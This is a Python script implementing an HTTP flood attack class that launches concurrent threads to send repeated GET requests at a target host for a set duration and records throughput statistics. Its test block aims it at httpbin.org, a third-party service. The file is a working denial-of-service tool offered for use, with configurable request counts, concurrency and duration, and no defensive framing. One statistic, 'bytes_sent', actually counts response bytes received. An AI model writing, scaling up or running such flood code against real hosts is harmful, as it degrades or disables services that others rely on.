#!/usr/bin/env python3
"""
Simple HTTP Flood Attack - Reliable implementation
"""

import time
import random
import requests
import threading
from typing import Dict, Any

class SimpleHTTPFlood:
    """Simple HTTP Flood Attack Implementation"""
    
    def __init__(self):
        self.is_running = False
        self.stats = {
            'requests_sent': 0,
            'successful_requests': 0,
            'failed_requests': 0,
            'bytes_sent': 0,
            'start_time': None,
            'end_time': None,
            'response_times': [],
            'status_codes': {},
            'errors': []
        }
        self.target = None
        self.params = None
        self.threads = []
        
    def start(self, target: Dict[str, Any], params: Dict[str, Any], attack_id: str):
        """Start the attack"""
        self.target = target
        self.params = params
        self.is_running = True
        self.stats['start_time'] = time.time()
        
        # Get parameters
        request_count = params.get('request_count', 100)
        concurrent_requests = params.get('concurrent_requests', 10)
        duration = params.get('duration', 60)
        
        print(f"Starting HTTP flood attack on {target['host']}")
        print(f"Parameters: {request_count} requests, {concurrent_requests} concurrent, {duration}s duration")
        
        # Start attack threads
        for i in range(concurrent_requests):
            thread = threading.Thread(target=self._attack_worker, args=(request_count // concurrent_requests,))
            thread.daemon = True
            thread.start()
            self.threads.append(thread)
        
        # Stop after duration
        if duration > 0:
            threading.Timer(duration, self.stop).start()
    
    def _attack_worker(self, requests_per_thread):
        """Worker thread for sending requests"""
        for i in range(requests_per_thread):
            if not self.is_running:
                break
                
            try:
                # Prepare URL
                protocol = 'https' if self.target.get('use_ssl', False) else 'http'
                port = self.target.get('port', 80)
                host = self.target['host']
                path = self.target.get('path', '/')
                
                # Remove protocol from host if present
                if host.startswith('http://') or host.startswith('https://'):
                    host = host.split('://', 1)[1]
                
                url = f"{protocol}://{host}:{port}{path}"
                
                # Send request
                start_time = time.time()
                response = requests.get(url, timeout=10)
                response_time = (time.time() - start_time) * 1000
                
                # Update stats
                self.stats['requests_sent'] += 1
                self.stats['bytes_sent'] += len(response.content)
                self.stats['response_times'].append(response_time)
                
                if response.status_code < 400:
                    self.stats['successful_requests'] += 1
                else:
                    self.stats['failed_requests'] += 1
                
                # Track status codes
                status = str(response.status_code)
                if status in self.stats['status_codes']:
                    self.stats['status_codes'][status] += 1
                else:
                    self.stats['status_codes'][status] = 1
                
                print(f"Request {self.stats['requests_sent']}: {response.status_code} ({response_time:.2f}ms)")
                
            except Exception as e:
                self.stats['failed_requests'] += 1
                self.stats['errors'].append(str(e))
                print(f"Request error: {e}")
            
            # Small delay between requests
            time.sleep(0.1)
    
    def stop(self):
        """Stop the attack"""
        self.is_running = False
        self.stats['end_time'] = time.time()
        print(f"Attack stopped. Total requests: {self.stats['requests_sent']}")
    
    def get_stats(self):
        """Get current statistics"""
        current_stats = self.stats.copy()
        
        if current_stats['start_time'] and current_stats['end_time']:
            current_stats['duration'] = current_stats['end_time'] - current_stats['start_time']
        elif current_stats['start_time']:
            current_stats['duration'] = time.time() - current_stats['start_time']
        else:
            current_stats['duration'] = 0
        
        # Calculate rates
        if current_stats['duration'] > 0:
            current_stats['requests_per_second'] = current_stats['requests_sent'] / current_stats['duration']
            current_stats['bytes_per_second'] = current_stats['bytes_sent'] / current_stats['duration']
        else:
            current_stats['requests_per_second'] = 0
            current_stats['bytes_per_second'] = 0
        
        # Calculate success rate
        total_requests = current_stats['requests_sent']
        successful_requests = current_stats['successful_requests']
        current_stats['success_rate'] = (successful_requests / total_requests * 100) if total_requests > 0 else 0
        
        return current_stats
    
    def is_attack_running(self):
        """Check if attack is running"""
        return self.is_running

# Test the attack
if __name__ == "__main__":
    attack = SimpleHTTPFlood()
    
    target = {
        'host': 'httpbin.org',
        'port': 80,
        'path': '/get',
        'use_ssl': False
    }
    
    params = {
        'request_count': 20,
        'concurrent_requests': 5,
        'duration': 10
    }
    
    attack.start(target, params, "test")
    
    # Monitor for 15 seconds
    for i in range(15):
        time.sleep(1)
        stats = attack.get_stats()
        print(f"Second {i+1}: {stats['requests_sent']} requests, {stats['success_rate']:.1f}% success")
    
    attack.stop()
    print(f"Final stats: {attack.get_stats()}")
